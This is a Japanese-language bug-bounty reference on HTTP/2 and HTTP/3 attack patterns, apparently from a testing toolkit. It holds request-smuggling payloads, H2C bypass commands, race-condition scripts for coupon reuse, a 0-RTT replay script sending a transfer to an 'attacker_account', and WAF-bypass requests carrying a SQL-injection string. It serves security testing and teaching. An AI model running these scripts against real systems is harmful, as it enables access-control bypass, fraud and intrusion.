# HTTP/2 攻撃パターン

## 概要

HTTP/2 は HTTP/1.1 を大幅に改善した次世代プロトコルであるが、リバースプロキシとバックエンドサーバーの間の実装差異、HTTP/1.1 へのダウングレード処理、プロトコル固有の機能が新たな攻撃面を生む。特に HTTP Request Smuggling の HTTP/2 拡張版と、Single-Packet Attack によるレースコンディションの最適化が重要である。

---

## H2C Smuggling (HTTP/2 Cleartext)

### 概要

H2C (HTTP/2 Cleartext) は TLS なしの HTTP/2 通信である。フロントエンドのリバースプロキシが `Upgrade: h2c` ヘッダーを適切に処理せずにバックエンドに転送する場合、バックエンドが HTTP/2 接続にアップグレードしてプロキシの認証・認可チェックをバイパスできる。

### 検出方法

```bash
# h2c アップグレードリクエストを送信
curl -v --http2 "http://target.com/" 2>&1 | grep -i "upgrade\|h2c\|http/2"

# Upgrade ヘッダーを手動で送信
curl -v \
  -H "Connection: Upgrade, HTTP2-Settings" \
  -H "Upgrade: h2c" \
  -H "HTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA" \
  "http://target.com/"

# フロントエンドが /internal や /admin を制限している場合のバイパス
python3 - <<'EOF'
import httpx

# 通常のリクエスト（403 が返ることを確認）
r = httpx.get("https://target.com/internal/admin")
print(f"Normal: {r.status_code}")

# H2C Smuggling でのバイパス試行
# (h2csmuggler ツールを使用)
import subprocess
result = subprocess.run([
    "h2csmuggler", "http://target.com/",
    "--test"
], capture_output=True, text=True)
print(result.stdout)
EOF
```

### h2csmuggler ツール使用

```bash
# h2csmuggler のインストール
pip3 install h2csmuggler

# 基本テスト
h2csmuggler http://target.com/ --test

# 内部パスへのアクセス試行
h2csmuggler http://target.com/ -x GET:https://target.com/internal/admin

# リバースプロキシが 80 番ポートで h2c を受け入れる場合
h2csmuggler http://target.com:80/ -x GET:https://target.com/admin/users
```

### 攻撃シナリオ

```
攻撃者 → [HTTPS] → Nginx/LB (認証チェック) → [HTTP/1.1] → バックエンド
                         ↓
攻撃者 → [HTTP Upgrade: h2c] → Nginx (h2c転送) → バックエンド
         (バックエンドがh2cを受け入れる場合、プロキシの認証をバイパス)
```

---

## HTTP/2 CONNECT でのトンネリング

### CONNECT メソッドで内部ネットワークへのアクセス

```bash
# HTTP/2 CONNECT を使用した内部サービスへのトンネリング
curl -v --http2 \
  -X CONNECT \
  --proxytunnel \
  -x target.com:443 \
  http://internal-service.local:8080/

# SSRF と組み合わせた内部アクセス
# HTTP/2 CONNECT が許可されている場合、SSRF の到達範囲が拡大
curl -v --http2 \
  -H "CONNECT internal.target.com:8080 HTTP/2" \
  https://target.com/
```

---

## HTTP/2 → HTTP/1.1 ダウングレード（Request Smuggling）

### H2.CL (Content-Length 注入)

HTTP/2 フロントエンドが Content-Length を変換せずにバックエンドに渡す場合、バックエンドが Content-Length を優先して解釈することで Request Smuggling が発生する。

```
フロントエンド: HTTP/2 (Content-Length を無視)
バックエンド: HTTP/1.1 (Content-Length を優先)
```

```
POST /request HTTP/2
Host: target.com
Content-Length: 0

GET /internal/admin HTTP/1.1
Host: target.com
X-Ignore: X
```

### H2.TE (Transfer-Encoding 注入)

```
POST /request HTTP/2
Host: target.com
Transfer-Encoding: chunked

0

GET /internal HTTP/1.1
Host: internal.target.com
```

### Burp Suite での H2 Smuggling テスト

1. Burp Suite Professional → Repeater
2. リクエストの右クリック → "Change request method" で HTTP/2 に変更
3. "Inspector" タブでヘッダーを追加（HTTP/2 の疑似ヘッダーを含む）
4. HTTP Request Smuggler Extension を使用して自動検出

```bash
# HTTP Request Smuggler (Burp Extension) でのスキャン
# または smuggler.py を使用
python3 smuggler.py -u https://target.com/ -t ALL

# h2smuggle ツール
h2smuggle https://target.com/ -v
```

---

## Single-Packet Attack（レースコンディション最適化）

### 概要

HTTP/2 は複数のリクエストを単一の TCP パケットに多重化できる。この特性を利用することで、従来の TCP レースコンディション攻撃（複数のTCP接続を使用）より精度の高い同時リクエスト送信が可能になる。

PortSwigger が 2023 年に発表した技術であり、従来は困難だったレースコンディションの悪用を大幅に容易にした。

### 従来の方法 vs Single-Packet Attack

```
従来:
Client → TCP Connection 1 → Server (ネットワーク遅延あり)
Client → TCP Connection 2 → Server (ネットワーク遅延あり)
→ 到達時刻にばらつきがある

Single-Packet Attack (HTTP/2):
Client → 1つのTCPパケット内に複数リクエストを多重化 → Server
→ サーバーがほぼ同時に受信 (ネットワーク遅延の影響なし)
```

### Turbo Intruder での実装

```python
# Burp Suite の Turbo Intruder スクリプト（Single-Packet Attack）
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=1,
                           requestsPerConnection=100,
                           pipeline=False,
                           engine=Engine.BURP2)  # HTTP/2 を使用

    # 同じリクエストを並列送信
    for i in range(20):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### Python での実装（httpx 使用）

```python
#!/usr/bin/env python3
"""HTTP/2 Single-Packet Attack でのレースコンディションテスト"""
import asyncio
import httpx
import time

TARGET = "https://target.com"
AUTH = {"Authorization": "Bearer USER_TOKEN"}

async def send_request(client, endpoint, payload):
    """単一リクエストの送信"""
    start = time.time()
    r = await client.post(f"{TARGET}{endpoint}", json=payload, headers=AUTH)
    elapsed = time.time() - start
    return r.status_code, r.text[:200], elapsed

async def single_packet_race(endpoint, payload, count=20):
    """HTTP/2 多重化による同時リクエスト送信"""
    async with httpx.AsyncClient(http2=True) as client:
        # 全リクエストを同時に送信（asyncio.gather = 同時実行）
        tasks = [
            send_request(client, endpoint, payload)
            for _ in range(count)
        ]
        results = await asyncio.gather(*tasks)

        success = [r for r in results if r[0] == 200]
        print(f"\n総リクエスト数: {count}")
        print(f"成功数: {len(success)}")
        print(f"最初の成功レスポンス: {success[0][1] if success else 'なし'}")
        return results

# クーポン重複適用テスト
asyncio.run(single_packet_race(
    "/api/coupon/apply",
    {"code": "SAVE50", "cart_id": "my_cart_id"},
    count=20
))
```

### race_condition.sh との連携

```bash
# 既存スクリプトで Single-Packet Attack
./scripts/scanner/race_condition.sh \
  --url "https://target.com/api/coupon/apply" \
  --method POST \
  --data '{"code": "SAVE50"}' \
  --count 20 \
  --http2
```

---

## HPACK 圧縮のサイドチャネル

### 概要

HTTP/2 の HPACK ヘッダー圧縮は、既に送信したヘッダーを参照して圧縮率を上げる。攻撃者が制御できるヘッダーと機密ヘッダーが同じ圧縮コンテキストを共有する場合、レスポンスサイズの差異から機密情報を推測できる可能性がある（CRIME 攻撃の HTTP/2 版）。

```python
#!/usr/bin/env python3
"""HPACK サイドチャネル検出（概念実証）"""
import httpx
import string

TARGET = "https://target.com"

def measure_response_size(headers):
    """レスポンスのワイヤーサイズを測定"""
    with httpx.Client(http2=True) as client:
        r = client.get(f"{TARGET}/api/user", headers=headers)
        # HTTP/2 の圧縮後のサイズを確認
        return len(r.content), r.headers

# Secret ヘッダー（例: Cookie）の推測
# レスポンスサイズが小さい = 圧縮率が高い = 推測した文字が正しい可能性
for char in string.ascii_letters + string.digits:
    guess = f"secret_prefix_{char}"
    size, _ = measure_response_size({"X-Guess": guess})
    print(f"Char: {char}, Size: {size}")
```

**注意**: HPACK サイドチャネルは実際の攻撃では非常に困難であり、理論的な脆弱性として報告されることが多い。

---

## 検出ロジック

```bash
# 1. HTTP/2 サポートの確認
curl -I --http2 https://target.com/ 2>&1 | grep -i "HTTP/2\|Upgrade\|Alt-Svc"

# 2. h2c (Cleartext HTTP/2) の確認
curl -v --http2 http://target.com/ 2>&1 | grep -i "upgrade\|h2c\|switching"

# 3. HTTP Request Smuggling の一般的なチェック
python3 smuggler.py -u https://target.com/ -v

# 4. レスポンスタイミングの確認（差異でバックエンド処理を推測）
for i in 1 2 3; do
    time curl -s -o /dev/null https://target.com/api/resource
done
```

---

## テスト手順

### H2C Smuggling テスト手順

1. ターゲットが HTTP/2 をサポートするか確認（`curl -I --http2`）
2. h2csmuggler で H2C アップグレードが可能か確認
3. 制限されたパス（/admin, /internal）への H2C 経由アクセスを試行
4. 成功した場合は影響範囲を文書化

### Single-Packet Attack テスト手順

1. レースコンディションが疑われるエンドポイントを特定
2. Burp Suite Turbo Intruder に Single-Packet Attack スクリプトをロード
3. HTTP/2 が有効なことを確認（`engine=Engine.BURP2`）
4. gate 機能を使って全リクエストを同時にリリース
5. レスポンスを比較して複数の成功レスポンスを確認

---

## ツール/スクリプト連携

```bash
# HTTP/2 レースコンディション
./scripts/scanner/race_condition.sh --http2 TARGET_URL

# SSRF チェック（H2C 経由）
./scripts/scanner/ssrf_check.sh TARGET_URL

# 403 バイパス（H2C Smuggling）
./scripts/discovery/fourohthree_bypass.sh TARGET_URL /internal/admin
```

---

## 報奨金傾向

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| H2C Smuggling → 認証バイパス | Critical | $5,000 - $30,000 |
| HTTP/2 Request Smuggling → Cache Poisoning | Critical | $5,000 - $25,000 |
| Single-Packet Attack → 二重送金 | Critical | $10,000 - $50,000 |
| H2C Smuggling → SSRF | High | $3,000 - $15,000 |
| HTTP/2 ダウングレード → Request Smuggling | High | $3,000 - $20,000 |
| CONNECT トンネリング | High | $2,000 - $10,000 |

---

## 参考資料

- PortSwigger: "Smashing the state machine" (2023) - Single-Packet Attack
- PortSwigger: "HTTP/2 desync attacks"
- 関連スクリプト: `scripts/scanner/race_condition.sh`
- 関連パターン: `references/attack_patterns/business_logic_patterns.md`
- 関連チェーン: `references/chain_templates/race_to_financial.md`

---

## 6. HTTP/3 (QUIC) 攻撃ベクトル

### 概要

HTTP/3 は UDP ベースの QUIC プロトコル上で動作する。TLS 1.3 が QUIC プロトコル自体に組み込まれており、接続確立が高速化される一方、新たな攻撃面が生まれる。特に 0-RTT リプレイ攻撃、バージョンダウングレード、Connection Migration の悪用が重要である。

### 攻撃パターン

#### 6.1 QUIC 固有の攻撃

##### Connection ID 操作

QUIC は Connection ID によってセッションを識別する。NAT リバインディングや経路変更に対応するためだが、Connection ID の管理に不備がある場合、別セッションへのルーティングが可能になる。

```bash
# QUIC Connection ID の観察
# tshark で QUIC パケットをキャプチャ
tshark -i eth0 -f "udp port 443" -Y "quic" \
  -T fields -e quic.dcid -e quic.scid -e quic.version 2>/dev/null

# ngtcp2 クライアントで Connection ID を観察
ngtcp2_client target.com 443 --no-quic-dump 2>&1 | grep -i "connection id"
```

```python
#!/usr/bin/env python3
"""QUIC Connection ID 操作の検証"""
import subprocess
import re

def observe_connection_ids(host, port=443, count=5):
    """複数接続の Connection ID パターンを分析"""
    ids = []
    for i in range(count):
        try:
            result = subprocess.run(
                ["curl", "--http3", "-sI", f"https://{host}:{port}/",
                 "--max-time", "5"],
                capture_output=True, text=True, timeout=10
            )
            print(f"Connection {i+1}: status={result.returncode}")
        except Exception as e:
            print(f"Connection {i+1}: error={e}")
    return ids

observe_connection_ids("target.com")
```

##### 0-RTT リプレイ攻撃

QUIC の 0-RTT (Early Data) は初回ハンドシェイクなしでデータ送信を可能にするが、リプレイ攻撃に対して脆弱である。状態変更を伴うリクエスト（POST、PUT 等）が 0-RTT で受け入れられる場合、リプレイによる二重実行が可能になる。

```bash
# 0-RTT サポートの確認
# curl 7.88+ が必要
curl -v --http3 "https://target.com/" 2>&1 | grep -iE "early_data|0-rtt|0rtt"

# openssl s_client で TLS 1.3 の early_data 確認
openssl s_client -connect target.com:443 -tls1_3 -early_data /dev/null 2>&1 | \
  grep -i "early"

# ngtcp2 で 0-RTT テスト
# 1回目: セッションチケットを保存
ngtcp2_client target.com 443 --session-file session.txt --tp-file tp.txt

# 2回目: 0-RTT で再接続
ngtcp2_client target.com 443 --session-file session.txt --tp-file tp.txt \
  --early-data-file request.bin
```

```python
#!/usr/bin/env python3
"""0-RTT リプレイ攻撃のテスト"""
import subprocess
import time
import json

def test_0rtt_replay(host, endpoint, method="POST", data=None):
    """0-RTT が有効な場合のリプレイ攻撃テスト"""

    # Step 1: 通常の HTTP/3 リクエストでセッション確立
    print("[*] Phase 1: Establishing session...")
    cmd_initial = [
        "curl", "--http3", "-v", "-X", method,
        f"https://{host}{endpoint}",
        "--max-time", "10"
    ]
    if data:
        cmd_initial.extend(["-d", data, "-H", "Content-Type: application/json"])

    result1 = subprocess.run(cmd_initial, capture_output=True, text=True)
    print(f"  Initial request: {result1.returncode}")

    # Step 2: 同じリクエストを短時間に複数回送信（0-RTT リプレイ模擬）
    print("[*] Phase 2: Replay attempts...")
    results = []
    for i in range(5):
        result = subprocess.run(cmd_initial, capture_output=True, text=True)
        results.append({
            "attempt": i + 1,
            "returncode": result.returncode,
            "stdout_len": len(result.stdout)
        })
        print(f"  Replay {i+1}: rc={result.returncode}")

    # 全て成功した場合、0-RTT リプレイに対する保護が不十分な可能性
    success_count = sum(1 for r in results if r["returncode"] == 0)
    if success_count == len(results):
        print(f"[!] All {len(results)} replay attempts succeeded - potential 0-RTT replay vulnerability")
    else:
        print(f"[*] {success_count}/{len(results)} succeeded")

    return results

# 状態変更を伴うエンドポイントでテスト
test_0rtt_replay("target.com", "/api/transfer", "POST",
                 '{"amount": 100, "to": "attacker_account"}')
```

##### Version Negotiation 攻撃

QUIC は Version Negotiation パケットでクライアントとサーバーの QUIC バージョンを交渉する。攻撃者が中間者として不正な Version Negotiation パケットを注入し、古いバージョンへのダウングレードを強制する可能性がある。

```bash
# サーバーがサポートする QUIC バージョンを確認
curl -v --http3 "https://target.com/" 2>&1 | grep -iE "quic|version|alt-svc"

# Alt-Svc ヘッダーから QUIC バージョンを抽出
curl -sI "https://target.com/" | grep -i "alt-svc" | \
  grep -oP 'h3(?:-\d+)?="[^"]+"'

# 古いバージョンのサポート確認
# h3-29, h3-Q050 等の古いドラフトバージョン
for ver in h3 h3-29 h3-Q050 h3-Q046 h3-Q043; do
  echo -n "Testing ${ver}: "
  curl -sI --http3 "https://target.com/" 2>&1 | \
    grep -c "${ver}" || echo "not found"
done
```

##### Connection Migration 悪用

QUIC は IP アドレスが変更されてもセッションを維持できる (Connection Migration)。この機能に不備がある場合、セッションハイジャックが可能になる。

```bash
# Connection Migration のテスト
# 異なる IP アドレスから同じ Connection ID で接続を試行

# ネットワークインターフェースを切り替えて接続を維持できるか
curl --http3 --interface eth0 "https://target.com/api/whoami" 2>&1
curl --http3 --interface wlan0 "https://target.com/api/whoami" 2>&1
# 両方で同じセッション/ユーザー情報が返る場合、Connection Migration が動作
```

#### 6.2 HTTP/3 → HTTP/1.1 ダウングレード

##### Alt-Svc ヘッダーの改竄

```bash
# Alt-Svc ヘッダーの確認
curl -sI "https://target.com/" | grep -i "alt-svc"
# 出力例: Alt-Svc: h3=":443"; ma=86400, h3-29=":443"

# HTTP/3 を無効化してフォールバックを強制
# 1. Alt-Svc を無視して HTTP/1.1 で接続
curl -s --http1.1 "https://target.com/api/sensitive" -o response_h1.txt

# 2. HTTP/3 で同じリクエスト
curl -s --http3 "https://target.com/api/sensitive" -o response_h3.txt

# 3. レスポンスの差異を比較
diff response_h1.txt response_h3.txt

# QUIC が無効化される条件の確認
# - UDP 443 がブロックされている場合
# - QUIC の接続が失敗した場合 (タイムアウト)
# → 自動的に HTTP/1.1 にフォールバック
```

```python
#!/usr/bin/env python3
"""HTTP/3 → HTTP/1.1 ダウングレードの差異分析"""
import subprocess
import json

def compare_protocol_responses(host, path="/"):
    """異なるプロトコルバージョンでのレスポンス差異を比較"""
    results = {}

    protocols = {
        "http1.1": ["curl", "-s", "-D-", "--http1.1", f"https://{host}{path}"],
        "http2":   ["curl", "-s", "-D-", "--http2",   f"https://{host}{path}"],
        "http3":   ["curl", "-s", "-D-", "--http3",   f"https://{host}{path}"],
    }

    for proto, cmd in protocols.items():
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
            headers, _, body = result.stdout.partition("\r\n\r\n")
            results[proto] = {
                "status": result.returncode,
                "headers_len": len(headers),
                "body_len": len(body),
                "body_hash": hash(body),
            }
        except Exception as e:
            results[proto] = {"error": str(e)}

    # 差異の分析
    protos = [p for p in results if "error" not in results[p]]
    if len(protos) >= 2:
        body_hashes = set(results[p]["body_hash"] for p in protos)
        if len(body_hashes) > 1:
            print(f"[!] Response body differs across protocols!")
            for p in protos:
                print(f"  {p}: body_len={results[p]['body_len']}")
        else:
            print("[*] Responses are consistent across protocols")

    return results

compare_protocol_responses("target.com", "/api/data")
```

##### ダウングレード後の既知攻撃

```
HTTP/3 がサポートされている環境で UDP 443 をブロック
  → ブラウザ/クライアントが HTTP/1.1 にフォールバック
  → HTTP/1.1 の既知の脆弱性を悪用:
    - HTTP Request Smuggling (CL.TE / TE.CL)
    - HTTP Response Splitting
    - Connection Reuse 攻撃
```

#### 6.3 QUIC プロトコルレベルの問題

##### UDP ベースの IP スプーフィング

```bash
# UDP 443 ポートの開放確認
nmap -sU -p 443 target.com

# QUIC の Retry パケットの有無を確認
# Retry パケットがない場合、IP スプーフィングのリスクが高い
tshark -i eth0 -f "udp port 443" -Y "quic.frame_type == 0x1d" 2>/dev/null
```

##### Amplification 攻撃

```bash
# QUIC Initial パケットのサイズ vs レスポンスサイズを確認
# RFC 9000 では Initial パケットは最低 1200 バイト以上
# レスポンスが Initial パケットの 3 倍を超える場合、Amplification のリスク

tshark -i eth0 -f "udp port 443" -Y "quic" \
  -T fields -e frame.len -e quic.long.packet_type 2>/dev/null | \
  head -20
```

##### ファイアウォール/IDS の QUIC 対応不備

```bash
# ファイアウォールが QUIC (UDP 443) を検査しているか確認
# HTTP/1.1 で WAF にブロックされるリクエストを HTTP/3 で試行

# WAF バイパステスト
# HTTP/1.1 (ブロックされる想定)
curl -s --http1.1 "https://target.com/api/data?id=1' OR '1'='1" -o waf_h1.txt

# HTTP/3 (WAF が UDP を検査しない場合バイパス可能)
curl -s --http3 "https://target.com/api/data?id=1' OR '1'='1" -o waf_h3.txt

# レスポンスの比較
diff waf_h1.txt waf_h3.txt
# HTTP/1.1 → WAF がブロック (403)
# HTTP/3  → WAF をバイパス (200 + SQLi 結果) の場合、脆弱
```

### 検出ロジック

```bash
# 1. Alt-Svc ヘッダーで HTTP/3 サポートを確認
curl -sI "https://target.com/" | grep -i "alt-svc.*h3"

# 2. UDP 443 ポートの開放確認
nmap -sU -p 443 --open target.com

# 3. curl --http3 でのアクセス試行 (curl 7.88+ が必要)
curl -sI --http3 "https://target.com/" 2>&1 | head -5

# 4. QUIC バージョンの列挙
curl -sI "https://target.com/" | grep -oP 'h3[^";,]*'

# 5. HTTP/3 と HTTP/1.1 のレスポンス差異確認
H1_STATUS=$(curl -s -o /dev/null -w "%{http_code}" --http1.1 "https://target.com/")
H3_STATUS=$(curl -s -o /dev/null -w "%{http_code}" --http3 "https://target.com/")
echo "HTTP/1.1: ${H1_STATUS}, HTTP/3: ${H3_STATUS}"
```

### テスト手順

1. **Alt-Svc ヘッダーで HTTP/3 サポートを確認**
   ```bash
   curl -sI "https://target.com/" | grep -i "alt-svc"
   ```

2. **curl --http3 でアクセス (curl 7.88+ が必要)**
   ```bash
   curl -v --http3 "https://target.com/" 2>&1 | grep -E "HTTP/3|Alt-Svc|QUIC"
   ```

3. **0-RTT のサポート確認**
   ```bash
   # TLS 1.3 early_data extension の有無
   openssl s_client -connect target.com:443 -tls1_3 2>&1 | grep -i "early"
   ```

4. **Connection Migration のテスト**
   ```bash
   # 異なるネットワークインターフェースからの接続維持を確認
   ```

5. **HTTP/3 と HTTP/1.1 のレスポンス差異比較**
   ```bash
   diff <(curl -s --http1.1 "https://target.com/") \
        <(curl -s --http3 "https://target.com/")
   ```

6. **WAF バイパステスト**
   ```bash
   # HTTP/1.1 でブロックされるペイロードを HTTP/3 で試行
   ```

### 報奨金

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| 0-RTT リプレイで状態変更 (送金等) | High-Critical | $2,000 - $10,000 |
| HTTP/3 WAF バイパス → SQLi/XSS | 元の脆弱性に依存 | 元の severity + $500-$2,000 |
| ダウングレード経由の攻撃 | 元の攻撃に依存 | 元の攻撃の severity に依存 |
| Connection Migration セッションハイジャック | High | $3,000 - $10,000 |
| QUIC Amplification (DDoS) | Medium | $500 - $2,000 |
| Version Negotiation ダウングレード | Medium | $500 - $2,000 |
